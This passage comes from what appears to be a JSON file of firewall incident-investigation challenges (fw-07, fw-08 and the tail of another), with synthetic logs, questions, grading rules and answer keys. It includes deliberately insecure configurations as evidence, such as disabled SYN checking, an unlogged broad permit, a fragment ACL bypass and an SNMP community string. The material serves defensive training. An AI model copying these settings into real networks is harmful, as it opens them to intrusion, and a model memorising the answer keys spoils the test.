        "sourceDevice": "siem-01",
        "timezone": "UTC",
        "content": "2026-12-10T18:01:10Z srx-core-01 RT_FLOW_SESSION_CREATE: policy=allow-dmz-ad-auth source-address=172.20.10.18 source-port=518 destination-address=10.50.30.22 destination-port=636 protocol-id=6\nQuery for tcp/445 in RT_FLOW logs (last 1h): 0 events returned."
      },
      {
        "id": "ev-5",
        "label": "dc-corp-01 Windows Security Event 5140",
        "category": "Host Telemetry",
        "formatHint": "syslog",
        "sourceDevice": "dc-corp-01",
        "timezone": "UTC",
        "content": "2026-12-10T18:02:44Z dc-corp-01 EventID=5140 SubjectUser=svc_web TargetShare=\\\\*\\ADMIN$ SourceAddress=172.20.10.18 SourcePort=501"
      }
    ],
    "topology": {
      "summary": "DMZ proxy communicates across srx-core-01 into the Internal zone containing dc-corp-01.",
      "nodes": [
        {
          "id": "web",
          "label": "web-dmz-02",
          "type": "server",
          "ipOrCidr": "172.20.10.18",
          "zone": "dmz",
          "evidenceIds": [
            "ev-3",
            "ev-4",
            "ev-5"
          ]
        },
        {
          "id": "srx",
          "label": "srx-core-01",
          "type": "firewall",
          "ipOrCidr": "172.20.10.1",
          "zone": "Security Gateway",
          "role": "Zone-Based Firewall",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-3"
          ]
        },
        {
          "id": "dc",
          "label": "dc-corp-01",
          "type": "server",
          "ipOrCidr": "10.50.30.22",
          "zone": "internal",
          "role": "Domain Controller",
          "evidenceIds": [
            "ev-3",
            "ev-5"
          ]
        }
      ],
      "links": [
        {
          "from": "web",
          "to": "srx",
          "label": "ge-0/0/1.0 (dmz)",
          "protocol": "TCP/445,636"
        },
        {
          "from": "srx",
          "to": "dc",
          "label": "ge-0/0/2.0 (internal)",
          "protocol": "TCP/445,636"
        }
      ]
    },
    "hints": [
      "Inspect policy order inside from-zone dmz to-zone internal in ev-2.",
      "Look at temp-dmz-migration: it allows destination-address any and application any, and has no log stanza.",
      "Correlate ev-3 session 88412 (tcp/445) with ev-4 (0 RT_FLOW events) to explain the SIEM blind spot."
    ],
    "investigationFields": [
      {
        "id": "leaking_policy",
        "label": "Over-Permissive SRX Policy Name",
        "prompt": "Select the exact SRX policy name allowing lateral DMZ-to-Internal access.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "pol-temp-dmz-migration",
            "label": "temp-dmz-migration"
          },
          {
            "id": "pol-allow-dmz-ad-auth",
            "label": "allow-dmz-ad-auth"
          },
          {
            "id": "pol-deny-all-dmz-internal",
            "label": "deny-all-dmz-internal"
          },
          {
            "id": "pol-allow-dmz-dns",
            "label": "allow-dmz-dns"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "abused_port",
        "label": "Abused Lateral Movement Protocol & Port",
        "prompt": "Identify the protocol and port abused between web-dmz-02 and dc-corp-01.",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "port-tcp-445",
            "label": "tcp/445 (SMB)"
          },
          {
            "id": "port-tcp-636",
            "label": "tcp/636 (LDAPS)"
          },
          {
            "id": "port-tcp-3389",
            "label": "tcp/3389 (RDP)"
          },
          {
            "id": "port-tcp-389",
            "label": "tcp/389 (LDAP)"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "siem_blind_spot",
        "label": "Why SIEM Saw Zero SMB Firewall Events",
        "prompt": "Why did SIEM record LDAPS traffic but miss the SMB connection?",
        "type": "single_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "blind-no-session-init",
            "label": "temp-dmz-migration has no `log { session-init; }` configured"
          },
          {
            "id": "blind-siem-offline",
            "label": "The SIEM syslog collector dropped all firewall logs during the window"
          },
          {
            "id": "blind-smb-l2-only",
            "label": "SMB traffic stayed at Layer 2 and never traversed srx-core-01"
          },
          {
            "id": "blind-encrypted-header",
            "label": "SMB encryption hid TCP port 445 from SRX session tables"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "remediation_actions",
        "label": "Required Firewall Remediation Steps",
        "prompt": "Select all required actions to remediate and prevent future silent bypasses.",
        "type": "multi_select",
        "weight": 25,
        "required": true,
        "options": [
          {
            "id": "delete_temp_policy",
            "label": "Delete the offending rule from dmz -> internal"
          },
          {
            "id": "verify_deny_logs",
            "label": "Confirm deny-all-dmz-internal retains log session-init"
          },
          {
            "id": "terminate_smb_session",
            "label": "Clear active session ID 88412 on srx-core-01"
          },
          {
            "id": "allow_any_internal_to_dmz",
            "label": "Permit application any in allow-dmz-ad-auth"
          },
          {
            "id": "disable_ldaps_logging",
            "label": "Remove logging from allow-dmz-ad-auth to match temp-dmz-migration"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "leaking_policy",
        "canonicalAnswer": "pol-temp-dmz-migration",
        "optionExplanations": {
          "pol-temp-dmz-migration": "`temp-dmz-migration` sits above `deny-all-dmz-internal` with `destination-address any`, `application any`, and no logging, allowing SMB from `web-dmz-02` to `dc-corp-01`.",
          "pol-allow-dmz-ad-auth": "`allow-dmz-ad-auth` strictly permits LDAPS (`tcp/636`) with logging enabled and did not permit SMB.",
          "pol-deny-all-dmz-internal": "`deny-all-dmz-internal` denies traffic and was shadowed by `temp-dmz-migration`.",
          "pol-allow-dmz-dns": "No `allow-dmz-dns` rule caused the SMB lateral movement in the SRX policy."
        },
        "missedGuidance": "Check the Policy-Name column in ev-3 and policy definitions in ev-2."
      },
      {
        "fieldId": "abused_port",
        "canonicalAnswer": "port-tcp-445",
        "optionExplanations": {
          "port-tcp-445": "SRX active flow session 88412 and Windows Event 5140 prove `web-dmz-02` (`172.20.10.18`) connected to `dc-corp-01` (`10.50.30.22`) over SMB (`tcp/445`).",
          "port-tcp-636": "TCP/636 (LDAPS) is the legitimate AD authentication flow logged by `allow-dmz-ad-auth`.",
          "port-tcp-3389": "No RDP (`tcp/3389`) flow appears between `web-dmz-02` and `dc-corp-01`.",
          "port-tcp-389": "Cleartext LDAP (`tcp/389`) is not the protocol shown in the SRX session snapshot."
        },
        "missedGuidance": "Identify the Windows ADMIN$ share port observed in ev-3 (445)."
      },
      {
        "fieldId": "siem_blind_spot",
        "canonicalAnswer": "blind-no-session-init",
        "optionExplanations": {
          "blind-no-session-init": "Unlike `allow-dmz-ad-auth`, `temp-dmz-migration` omits `then { log { session-init; } }`, so `srx-core-01` silently permitted SMB without emitting SIEM logs.",
          "blind-siem-offline": "SIEM successfully recorded LDAPS events during the exact same timeframe, proving the collector was online.",
          "blind-smb-l2-only": "SRX session table entry 88412 proves the SMB flow did traverse `srx-core-01` between `dmz` and `internal` zones.",
          "blind-encrypted-header": "SMB payload encryption never hides Layer 4 TCP port 445 from firewall policy logging."
        },
        "missedGuidance": "Compare the \"then\" clause of allow-dmz-ad-auth vs temp-dmz-migration in ev-2."
      },
      {
        "fieldId": "remediation_actions",
        "canonicalAnswer": [
          "delete_temp_policy",
          "verify_deny_logs",
          "terminate_smb_session"
        ],
        "optionExplanations": {
          "delete_temp_policy": "Deleting `temp-dmz-migration` restores least-privilege zone separation between DMZ and Internal.",
          "verify_deny_logs": "Keeping `log session-init` on `deny-all-dmz-internal` guarantees future unauthorized attempts alert SIEM.",
          "terminate_smb_session": "Deleting a firewall rule does not always terminate already-established stateful sessions; clearing session 88412 cuts off active access immediately.",
          "allow_any_internal_to_dmz": "Opening `application any` in `allow-dmz-ad-auth` recreates the exact same lateral-movement hole.",
          "disable_ldaps_logging": "Removing logging reduces audit visibility rather than fixing the bypass."
        },
        "missedGuidance": "Delete the migration rule, verify deny-all logs remain on, and clear the open SMB flow; never open application any."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "leaking_policy": "pol-temp-dmz-migration",
        "abused_port": "port-tcp-445",
        "siem_blind_spot": "blind-no-session-init",
        "remediation_actions": [
          "delete_temp_policy",
          "verify_deny_logs",
          "terminate_smb_session"
        ]
      },
      "incidentSummary": "Unremoved Juniper SRX policy temp-dmz-migration permitted application any from DMZ to Internal without logging, allowing 172.20.10.18 to reach dc-corp-01 over SMB (tcp/445) silently.",
      "rootCause": "temp-dmz-migration sat directly above deny-all-dmz-internal with wildcard destination-address any and application any, and omitted \"then { log { session-init; } }\".",
      "supportingEvidence": [
        {
          "artifactId": "ev-2",
          "artifactLabel": "srx-core-01 Inter-Zone Security Policy",
          "finding": "Policy temp-dmz-migration specifies destination-address any, application any, and no log block.",
          "supportsConclusion": "Explains both policy bypass and logging blind spot."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "srx-core-01 Active Flow Sessions Snapshot",
          "finding": "Session 88412 matches temp-dmz-migration for 172.20.10.18 -> 10.50.30.22:445.",
          "supportsConclusion": "Confirms live DMZ-to-DC SMB flow."
        },
        {
          "artifactId": "ev-5",
          "artifactLabel": "dc-corp-01 Windows Security Event 5140",
          "finding": "Event 5140 shows ADMIN$ share access from 172.20.10.18.",
          "supportsConclusion": "Proves active lateral movement impact."
        }
      ],
      "stepByStepWalkthrough": [
        "Trace the SMB session in ev-3 (88412) back to policy temp-dmz-migration in ev-2.",
        "Confirm why SIEM lacked RT_FLOW_SESSION_CREATE records for tcp/445: no log statement exists in temp-dmz-migration.",
        "Correlate ev-5 showing ADMIN$ access on dc-corp-01.",
        "Delete temp-dmz-migration, kill session 88412, and quarantine web-dmz-02."
      ],
      "containmentSteps": [
        "Delete temp-dmz-migration and commit on srx-core-01.",
        "Run `clear security flow session session-identifier 88412`.",
        "Disable svc_web and isolate web-dmz-02."
      ],
      "remediationSteps": [
        "Enforce policy governance requiring log session-init on all inter-zone permit policies.",
        "Restrict DMZ->Internal strictly to explicit host destinations and junos-ldaps."
      ],
      "verificationSteps": [
        "Run `show security flow session source-prefix 172.20.10.18` to confirm SMB flow is gone.",
        "Verify subsequent tcp/445 probes match deny-all-dmz-internal and emit RT_FLOW logs."
      ],
      "keyTakeaways": [
        "Zone policies permitting \"application any\" collapse DMZ isolation completely.",
        "Unlogged permit policies create dangerous SIEM blind spots during lateral movement."
      ],
      "mitreTechniques": [
        "T1021.002 - SMB/Windows Admin Shares",
        "T1562.004 - Impair Defenses: Firewall"
      ],
      "references": [
        {
          "title": "Juniper Junos Security Policy & Logging Best Practices",
          "identifier": "JUNOS-SECPOL-LOG"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-07",
    "incidentId": "INC-ACA-FW-07",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 7,
    "title": "Asymmetric Routing & State-Check Bypass Exposing Payment API",
    "difficulty": "Hard",
    "severity": "Critical",
    "environment": "Dual-Homed Active/Active Perimeter Firewalls",
    "estimatedMinutes": 20,
    "tags": [
      "asymmetric-routing",
      "tcp-state-bypass",
      "dual-firewall",
      "payment-api"
    ],
    "learningObjectives": [
      "Correlate dual-firewall drop counters and routing metrics to diagnose asymmetric TCP paths",
      "Identify dangerous emergency firewall state-bypass settings introduced during troubleshooting",
      "Design a safe fix that restores symmetric routing before re-enabling strict stateful TCP inspection"
    ],
    "briefing": "Following an OSPF maintenance window at 02:00 UTC, clients reported timeouts to the Payment API on port 8443. An on-call engineer applied an emergency sysctl/firewall change at 02:25 UTC that restored connectivity—but an hour later, an external host sent out-of-state TCP ACK/FIN probes and bypassed firewall inspection into the payment zone.",
    "objective": "Analyze the two firewall configs, state-table logs, OSPF routing snapshot, and emergency change diff to pinpoint which firewall broke symmetry, what unsafe state-check setting was disabled, and the safe sequence of remediation.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "fw-east Stateful Drop Log (Pre-Workaround 02:04 UTC)",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "fw-east",
        "timezone": "UTC",
        "content": "2026-12-11T02:04:11Z fw-east DROP TCP-STATE: Non-SYN packet without matching session src=10.70.4.15:8443 dst=192.0.2.60:55110 flags=SA\n2026-12-11T02:04:13Z fw-east DROP TCP-STATE: Non-SYN packet without matching session src=10.70.4.15:8443 dst=192.0.2.61:44912 flags=SA"
      },
      {
        "id": "ev-2",
        "label": "fw-west Session Table Snapshot (02:04 UTC)",
        "category": "State Table",
        "formatHint": "table",
        "sourceDevice": "fw-west",
        "content": "Session | Client         | Server          | State     | Packets-In | Packets-Out\n44102   | 192.0.2.60     | 10.70.4.15:8443 | SYN_SENT  | 3          | 0\n44103   | 192.0.2.61     | 10.70.4.15:8443 | SYN_SENT  | 3          | 0"
      },
      {
        "id": "ev-3",
        "label": "Core Switch (sw-core-01) OSPF Routing Change at 02:00 UTC",
        "category": "Routing Telemetry",
        "formatHint": "config",
        "sourceDevice": "sw-core-01",
        "content": "route-history 2026-12-11T02:00:00Z:\n  default route 0.0.0.0/0 preferred next-hop changed: 10.70.0.2 (fw-west) cost 100 -> 10.70.0.1 (fw-east) cost 10\n  inbound VIP advertisement 198.51.100.15/32 still prefers ISP peering via fw-west (metric 5)."
      },
      {
        "id": "ev-4",
        "label": "Emergency Firewall Change Audit (02:25 UTC)",
        "category": "Change Log",
        "formatHint": "config",
        "sourceDevice": "fw-east",
        "content": "# Applied on fw-east at 02:25:14Z by oncall-neteng:\nset firewall state-policy tcp check-syn-on-session-create disable\nset firewall policy PAYMENT_IN rule 5 action permit destination 10.70.4.0/24 log disable"
      },
      {
        "id": "ev-5",
        "label": "IDS Alert on Payment Subnet (03:31 UTC)",
        "category": "IDS Alert",
        "formatHint": "syslog",
        "sourceDevice": "ids-pay-01",
        "timezone": "UTC",
        "content": "2026-12-11T03:31:08Z ids-pay-01 ALERT Asymmetric/Invalid-State TCP Payload Passing fw-east SRC=203.0.113.177:60221 DST=10.70.4.15:8443 FLAGS=PA SEQ_GAP=TRUE\n2026-12-11T03:31:09Z ids-pay-01 NOTE  Packet bypassed SYN check via fw-east and reached 10.70.4.15 directly."
      }
    ],
    "topology": {
      "summary": "Inbound requests arrive via fw-west while internal default-route changes send return SYN-ACKs via fw-east.",
      "nodes": [
        {
          "id": "cli",
          "label": "API Clients / External",
          "type": "endpoint",
          "ipOrCidr": "192.0.2.0/24",
          "zone": "External",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-5"
          ]
        },
        {
          "id": "fww",
          "label": "fw-west",
          "type": "firewall",
          "ipOrCidr": "10.70.0.2",
          "zone": "Perimeter",
          "role": "ISP Primary Ingress",
          "evidenceIds": [
            "ev-2",
            "ev-3"
          ]
        },
        {
          "id": "fwe",
          "label": "fw-east",
          "type": "firewall",
          "ipOrCidr": "10.70.0.1",
          "zone": "Perimeter",
          "role": "Internal Default Next-Hop",
          "evidenceIds": [
            "ev-1",
            "ev-4",
            "ev-5"
          ]
        },
        {
          "id": "core",
          "label": "sw-core-01",
          "type": "switch",
          "ipOrCidr": "10.70.0.254",
          "zone": "Core",
          "evidenceIds": [
            "ev-3"
          ]
        },
        {
          "id": "pay",
          "label": "Payment API",
          "type": "server",
          "ipOrCidr": "10.70.4.15",
          "zone": "Payment Zone",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-5"
          ]
        }
      ],
      "links": [
        {
          "from": "cli",
          "to": "fww",
          "label": "Inbound SYN",
          "protocol": "TCP/8443"
        },
        {
          "from": "fww",
          "to": "core",
          "label": "Ingress Path",
          "protocol": "OSPF"
        },
        {
          "from": "core",
          "to": "pay",
          "label": "Payment VLAN",
          "protocol": "TCP/8443"
        },
        {
          "from": "core",
          "to": "fwe",
          "label": "Return Default Route (Cost 10)",
          "protocol": "SYN-ACK"
        },
        {
          "from": "fwe",
          "to": "cli",
          "label": "Egress Asymmetry",
          "protocol": "TCP/8443"
        }
      ]
    },
    "hints": [
      "Correlate ev-2 (SYN arrives at one perimeter firewall) with ev-1 (SYN-ACK returns across the peer firewall that lacks a matching session state).",
      "Look at ev-3 to understand why sw-core-01 started sending return traffic to fw-east at 02:00 UTC.",
      "Check ev-4: disabling check-syn-on-session-create plus rule 5 turned fw-east into a stateless pass-through for crafted packets from 203.0.113.177."
    ],
    "investigationFields": [
      {
        "id": "protected_service_ip",
        "label": "Exposed Internal Payment API IP",
        "prompt": "Identify the internal Payment API host IP affected by both the asymmetry and subsequent bypass.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "pay-10-70-4-15",
            "label": "10.70.4.15"
          },
          {
            "id": "pay-203-0-113-177",
            "label": "203.0.113.177"
          },
          {
            "id": "pay-10-70-0-1",
            "label": "10.70.0.1"
          },
          {
            "id": "pay-198-51-100-15",
            "label": "198.51.100.15"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "unsafe_device",
        "label": "Firewall With Disabled TCP State Enforcement",
        "prompt": "Which firewall received the unsafe SYN-check disablement at 02:25 UTC?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "dev-fw-east",
            "label": "fw-east"
          },
          {
            "id": "dev-fw-west",
            "label": "fw-west"
          },
          {
            "id": "dev-sw-core-01",
            "label": "sw-core-01"
          },
          {
            "id": "dev-pay-api-01",
            "label": "pay-api-01"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "external_bypasser",
        "label": "External IP Exploiting Disabled State Enforcement",
        "prompt": "Identify the external IP that sent invalid-state TCP payloads at 03:31 UTC.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "ext-203-0-113-177",
            "label": "203.0.113.177"
          },
          {
            "id": "ext-192-0-2-60",
            "label": "192.0.2.60"
          },
          {
            "id": "ext-192-0-2-61",
            "label": "192.0.2.61"
          },
          {
            "id": "ext-198-51-100-15",
            "label": "198.51.100.15"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "root_cause_chain",
        "label": "Root-Cause Failure Sequence",
        "prompt": "Select the accurate summary of both the routing cause of the outage and why the 02:25 UTC workaround introduced a vulnerability.",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "chain-ospf-asymm-syn",
            "label": "OSPF metric change created asymmetric routing between fw-west and fw-east; disabling SYN check let non-SYN packets bypass firewall state"
          },
          {
            "id": "chain-bgp-hijack-nat",
            "label": "External BGP hijacking broke NAT pools on fw-west and forced cleartext HTTP fallback"
          },
          {
            "id": "chain-arp-flood-cpu",
            "label": "An ARP flood exhausted fw-east CPU and caused it to drop all rules"
          },
          {
            "id": "chain-expired-tls",
            "label": "An expired TLS certificate on 10.70.4.15 caused fw-east to drop SYN-ACK packets"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "safe_remediation_order",
        "label": "Safe Remediation Actions",
        "prompt": "Select all required actions to fix connectivity AND restore strict security.",
        "type": "multi_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "restore_symmetry",
            "label": "Restore symmetric routing (prefer fw-west cost or synchronize firewall state / SNAT)"
          },
          {
            "id": "reenable_syn_check",
            "label": "Re-enable check-syn-on-session-create on the asymmetrically bypassing firewall"
          },
          {
            "id": "remove_rule5_permit",
            "label": "Remove emergency rule 5 broad permit and restore logging on the misconfigured firewall"
          },
          {
            "id": "disable_state_on_west",
            "label": "Disable SYN state checking on fw-west to match the peer firewall"
          },
          {
            "id": "remove_ids_payment",
            "label": "Bypass IDS inspection on the Payment subnet to reduce alerts"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "protected_service_ip",
        "canonicalAnswer": "pay-10-70-4-15",
        "optionExplanations": {
          "pay-10-70-4-15": "All five artifacts track traffic to and from the Payment API host at `10.70.4.15` (`tcp/8443`).",
          "pay-203-0-113-177": "`203.0.113.177` is the external attacker IP exploiting the disabled SYN state check.",
          "pay-10-70-0-1": "`10.70.0.1` is the firewall transit next-hop IP, not the Payment API host.",
          "pay-198-51-100-15": "`198.51.100.15` is an external client/VIP address, not the internal Payment API IP."
        },
        "missedGuidance": "Check ev-1, ev-2, and ev-5 for the payment API IP."
      },
      {
        "fieldId": "unsafe_device",
        "canonicalAnswer": "dev-fw-east",
        "optionExplanations": {
          "dev-fw-east": "The 02:25 UTC emergency change audit shows `check-syn-on-session-create` disabled and rule 5 broadened on `fw-east`.",
          "dev-fw-west": "`fw-west` retained strict stateful SYN checking throughout the incident.",
          "dev-sw-core-01": "`sw-core-01` had the 02:00 UTC OSPF metric change that caused asymmetric routing, not the firewall SYN-check disablement.",
          "dev-pay-api-01": "`pay-api-01` is the protected server, not a perimeter firewall."
        },
        "missedGuidance": "Check which firewall received the 02:25 UTC change in ev-4."
      },
      {
        "fieldId": "external_bypasser",
        "canonicalAnswer": "ext-203-0-113-177",
        "optionExplanations": {
          "ext-203-0-113-177": "The 03:31 UTC IDS alert on the Payment subnet explicitly records `203.0.113.177` injecting mid-stream non-SYN TCP packets through `fw-east`.",
          "ext-192-0-2-60": "`192.0.2.60` is the legitimate client seen during the 02:04 UTC asymmetric outage.",
          "ext-192-0-2-61": "`192.0.2.61` is a normal external client from the pre-workaround drop log, not the 03:31 UTC attacker.",
          "ext-198-51-100-15": "`198.51.100.15` is not the attacker IP flagged in the 03:31 UTC IDS alert."
        },
        "missedGuidance": "Read SRC= in ev-5 IDS alert."
      },
      {
        "fieldId": "root_cause_chain",
        "canonicalAnswer": "chain-ospf-asymm-syn",
        "optionExplanations": {
          "chain-ospf-asymm-syn": "At 02:00 UTC `sw-core-01` altered OSPF costs so return traffic exited `fw-east` while inbound SYN entered `fw-west`; disabling TCP SYN checking on `fw-east` allowed unsolicited non-SYN packets to create sessions.",
          "chain-bgp-hijack-nat": "The routing change was an internal OSPF metric edit on `sw-core-01`, not an external BGP hijack.",
          "chain-arp-flood-cpu": "No ARP flood or CPU exhaustion occurred; the drop was caused by asymmetric TCP state.",
          "chain-expired-tls": "Firewalls drop mid-stream SYN-ACKs due to missing TCP session state, not application TLS certificates."
        },
        "missedGuidance": "Connect the 02:00 UTC OSPF asymmetry with the 02:25 UTC SYN state bypass."
      },
      {
        "fieldId": "safe_remediation_order",
        "canonicalAnswer": [
          "restore_symmetry",
          "reenable_syn_check",
          "remove_rule5_permit"
        ],
        "optionExplanations": {
          "restore_symmetry": "Fixing OSPF path symmetry (or implementing HA state sync) resolves the root cause of the 02:04 UTC return drops cleanly.",
          "reenable_syn_check": "Re-enabling `check-syn-on-session-create` on `fw-east` restores stateful TCP handshake enforcement.",
          "remove_rule5_permit": "Deleting the emergency broad permit rule and restoring logging closes the unauthorized access window.",
          "disable_state_on_west": "Disabling SYN checking on `fw-west` exposes both perimeter firewalls to stateless bypass attacks.",
          "remove_ids_payment": "Bypassing IDS eliminates detection visibility on a critical payment tier."
        },
        "missedGuidance": "Restore routing symmetry first, then re-enable strict TCP state enforcement and remove rule 5."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "protected_service_ip": "pay-10-70-4-15",
        "unsafe_device": "dev-fw-east",
        "external_bypasser": "ext-203-0-113-177",
        "root_cause_chain": "chain-ospf-asymm-syn",
        "safe_remediation_order": [
          "restore_symmetry",
          "reenable_syn_check",
          "remove_rule5_permit"
        ]
      },
      "incidentSummary": "An OSPF default-route change routed Payment API return traffic through fw-east while inbound SYNs entered fw-west. Disabling TCP SYN verification on fw-east temporarily masked the outage but allowed 203.0.113.177 to inject out-of-state packets.",
      "rootCause": "Asymmetric traffic across independent stateful firewalls caused fw-east to drop return SYN-ACKs. Instead of fixing the OSPF cost asymmetry or enabling firewall state sync, the engineer disabled `check-syn-on-session-create` and added an unlogged broad permit on fw-east.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "fw-east Stateful Drop Log",
          "finding": "fw-east dropped flags=SA from 10.70.4.15:8443 due to missing session state.",
          "supportsConclusion": "Classic asymmetric return traffic signature."
        },
        {
          "artifactId": "ev-3",
          "artifactLabel": "sw-core-01 OSPF Routing Change",
          "finding": "Default route flipped to fw-east cost 10 while inbound VIP remained on fw-west.",
          "supportsConclusion": "Pinpoints exact root cause of traffic split."
        },
        {
          "artifactId": "ev-4",
          "artifactLabel": "Emergency Firewall Change Audit",
          "finding": "Disabled check-syn-on-session-create and added unlogged permit rule 5 on fw-east.",
          "supportsConclusion": "Explains the 03:31 UTC bypass."
        }
      ],
      "stepByStepWalkthrough": [
        "Observe SYNs hitting fw-west (ev-2) while SYN-ACKs hit fw-east (ev-1).",
        "Confirm OSPF cost change at 02:00 UTC in ev-3 split forward and return paths.",
        "Note the 02:25 UTC emergency workaround in ev-4 removed strict SYN checking and logging.",
        "Correlate ev-5 showing 203.0.113.177 sending arbitrary PSH-ACK packets with sequence gaps straight through fw-east."
      ],
      "containmentSteps": [
        "Block 203.0.113.177 immediately at perimeter.",
        "Restore OSPF next-hop preference toward fw-west (or enable A/A session clustering), then re-enable SYN state checks."
      ],
      "remediationSteps": [
        "Revert emergency rule 5 and re-enable `check-syn-on-session-create` on fw-east.",
        "Deploy firewall HA state synchronization or symmetric PBR/SNAT for dual-homed VIPs."
      ],
      "verificationSteps": [
        "Verify fw-west session states transition cleanly from SYN_SENT to ESTABLISHED with bidirectional packet counts.",
        "Replay a PSH-ACK probe with no SYN and verify fw-east drops it."
      ],
      "keyTakeaways": [
        "Never fix asymmetric stateful drops by turning off TCP state enforcement.",
        "Stateful firewalls require symmetric routing or synchronized state tables."
      ],
      "mitreTechniques": [
        "T1562.004 - Disable or Modify System Firewall",
        "T1205 - Traffic Signaling"
      ],
      "references": [
        {
          "title": "NIST SP 800-41 Rev. 1 — Stateful Firewall Architecture & Routing Symmetry",
          "identifier": "NIST-800-41r1"
        }
      ]
    },
    "contentVersion": "3.0"
  },
  {
    "challengeId": "fw-08",
    "incidentId": "INC-ACA-FW-08",
    "topicSlug": "firewall-acl-security",
    "orderInTopic": 8,
    "title": "IP Fragmentation ACL Rule Bypassing SNMP Management Block",
    "difficulty": "Hard",
    "severity": "High",
    "environment": "Cisco IOS-XE Core Distribution & Management Plane",
    "estimatedMinutes": 20,
    "tags": [
      "ip-fragments",
      "acl-bypass",
      "snmp",
      "cisco-ios-xe"
    ],
    "learningObjectives": [
      "Recognize why \"permit ... fragments\" rules placed before port-specific denies allow L4 filter evasion",
      "Correlate packet fragmentation logs with SNMPv2c management-plane unauthorized queries",
      "Remediate fragmented-packet handling safely without breaking legitimate path MTU flows"
    ],
    "briefing": "Monitoring indicates internal distribution switch sw-dist-04 answered SNMPv2c `get-bulk` queries from external host 203.0.113.190, dumping the entire ARP and routing tables. Edge router rtr-core-01 explicitly denies SNMP inbound—yet packets still reached the management VLAN.",
    "objective": "Analyze the edge ACL, IP fragment telemetry, switch SNMP logs, and firewall counters to identify the dangerous fragment ACE, the exposed UDP service, and the exact remediation required.",
    "evidence": [
      {
        "id": "ev-1",
        "label": "rtr-core-01 Ingress ACL MGMT_PROTECT",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "rtr-core-01",
        "content": "interface GigabitEthernet0/0/1\n description Transit Ingress to Internal Management\n ip access-group MGMT_PROTECT in\n!\nip access-list extended MGMT_PROTECT\n 10 permit udp any 10.99.1.0 0.0.0.255 fragments log\n 20 deny   udp any 10.99.1.0 0.0.0.255 eq snmp log\n 30 deny   tcp any 10.99.1.0 0.0.0.255 eq 22 log\n 40 permit tcp 10.99.0.0 0.0.0.255 10.99.1.0 0.0.0.255 eq 22\n 50 deny   ip any any log"
      },
      {
        "id": "ev-2",
        "label": "MGMT_PROTECT ACL Counters",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "rtr-core-01",
        "content": "Extended IP access list MGMT_PROTECT\n    10 permit udp any 10.99.1.0 0.0.0.255 fragments log (318 matches)\n    20 deny udp any 10.99.1.0 0.0.0.255 eq snmp log (4 matches)\n    30 deny tcp any 10.99.1.0 0.0.0.255 eq 22 log (89 matches)\n    40 permit tcp 10.99.0.0 0.0.0.255 10.99.1.0 0.0.0.255 eq 22 (4120 matches)\n    50 deny ip any any log (712 matches)"
      },
      {
        "id": "ev-3",
        "label": "Packet Capture Header Decode on Gi0/0/1",
        "category": "PCAP Summary",
        "formatHint": "pcap",
        "sourceDevice": "tap-edge-01",
        "content": "Frame 101: IP 203.0.113.190 -> 10.99.1.10 | Proto=UDP (17) | IP Flags=MF (More Fragments), Offset=0 | IP Len=28 (UDP hdr only: sport=49100 dport=161)\nFrame 102: IP 203.0.113.190 -> 10.99.1.10 | IP Flags=0, Offset=1 | Payload=SNMPv2c get-bulk\nFrame 103: IP 203.0.113.190 -> 10.99.1.10 | IP Flags=MF, Offset=0, Len=24 | Non-initial fragment Offset=8 carries UDP sport=51920 dport=161"
      },
      {
        "id": "ev-4",
        "label": "sw-dist-04 SNMP Audit & Config",
        "category": "Device Configuration",
        "formatHint": "config",
        "sourceDevice": "sw-dist-04",
        "content": "snmp-server community prodReadOnly2026 RO\n2026-12-11T09:12:41Z %SNMP-5-COLDSTART / AUDIT: Successful SNMPv2c query from 203.0.113.190"
      },
      {
        "id": "ev-5",
        "label": "Syslog Fragment Matches (rtr-core-01)",
        "category": "Firewall Logs",
        "formatHint": "syslog",
        "sourceDevice": "rtr-core-01",
        "timezone": "UTC",
        "content": "2026-12-11T09:12:40Z rtr-core-01 %SEC-6-IPACCESSLOGP: list MGMT_PROTECT permitted udp 203.0.113.190(0) -> 10.99.1.10(0), 21 packets (frag=1)"
      }
    ],
    "topology": {
      "summary": "Fragmented UDP traffic traverses rtr-core-01 Gi0/0/1 into Management VLAN 10.99.1.0/24.",
      "nodes": [
        {
          "id": "ext",
          "label": "External Host",
          "type": "endpoint",
          "ipOrCidr": "203.0.113.190",
          "zone": "External",
          "evidenceIds": [
            "ev-3",
            "ev-4",
            "ev-5"
          ]
        },
        {
          "id": "rtr",
          "label": "rtr-core-01",
          "type": "router",
          "ipOrCidr": "10.99.1.1",
          "zone": "Core Edge",
          "evidenceIds": [
            "ev-1",
            "ev-2",
            "ev-5"
          ]
        },
        {
          "id": "sw",
